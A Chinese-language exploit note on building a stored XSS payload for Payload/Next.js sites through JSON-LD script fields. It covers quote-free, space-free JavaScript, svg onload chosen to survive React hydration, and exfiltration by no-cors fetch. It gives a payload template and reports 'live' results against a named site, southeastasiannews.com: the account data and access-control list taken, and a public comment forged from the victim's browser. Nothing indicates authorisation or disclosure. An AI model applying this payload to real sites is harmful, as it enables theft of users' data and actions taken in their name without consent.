# Payload/Next.js JSON-LD 存储型 XSS 的免引号 JS 构造法（线上实证）

## 适用条件
- 用户可控字段被原样写入 `<script type="application/ld+json">`（`<` `>` `/` 不转义，仅引号被加反斜杠）
- 站点无 CSP（或有但允许内联事件）
- 目标页为 React/Next.js（水合会重建 ld+json script 并删除注入元素）

## 构造要点（每个坑都实测踩过）
1. 注入点放正文/描述类字段（会进 JSON-LD 的 text/excerpt），title 保持正常——title 会进 slug，超长 slug（>~1000字符）导致详情页 404。
2. sanitizer 只转义 '/" 时，**反引号存活**：JS 字符串全部用模板字符串。
3. 无引号 HTML 属性值（onload=/onerror=）中：裸 `>` 是标签终止符（禁箭头函数）；**空白即终止**（`function X(t)`、`return r` 的空格都是坑）——JS 必须零空格：`X=function(t){...}`、嵌套 `r.text().then(function(t){...})` 替代 return。
4. 对象 key 不能直接用模板字符串：``{`Content-Type`:`x`}`` 语法错误，必须 ``{[`Content-Type`]:`x`}``。
5. 用 `<svg onload=JS>`（元素插入同步派发）不用 `<img src=x onerror>`（需网络往返；React 水合 error #418 会删注入元素）。执行判据用 console.log 标记（Chrome --enable-logging=stderr 看 INFO:CONSOLE）或外带回执，**不要用 dump-dom 的 title**（会被水合重置）。
6. 外带：https 页面 fetch `http://127.0.0.1:<port>`（127.0.0.1 视为 secure）mode:`no-cors` POST 可送达本机监听。

## payload 模板（text 字段）
`XXX</script><svg onload=<JS></svg><img src=x onerror=<JS>>`

## 实证结果（2026-11-04, southeastasiannews.com）
线上帖 id=5562：console EX5-ONLOAD-FIRED；外带 /api/users/me 与完整 /api/access ACL；受害浏览器代发公开评论 id=1680659（GET /api/comments/1680659 200 复核）。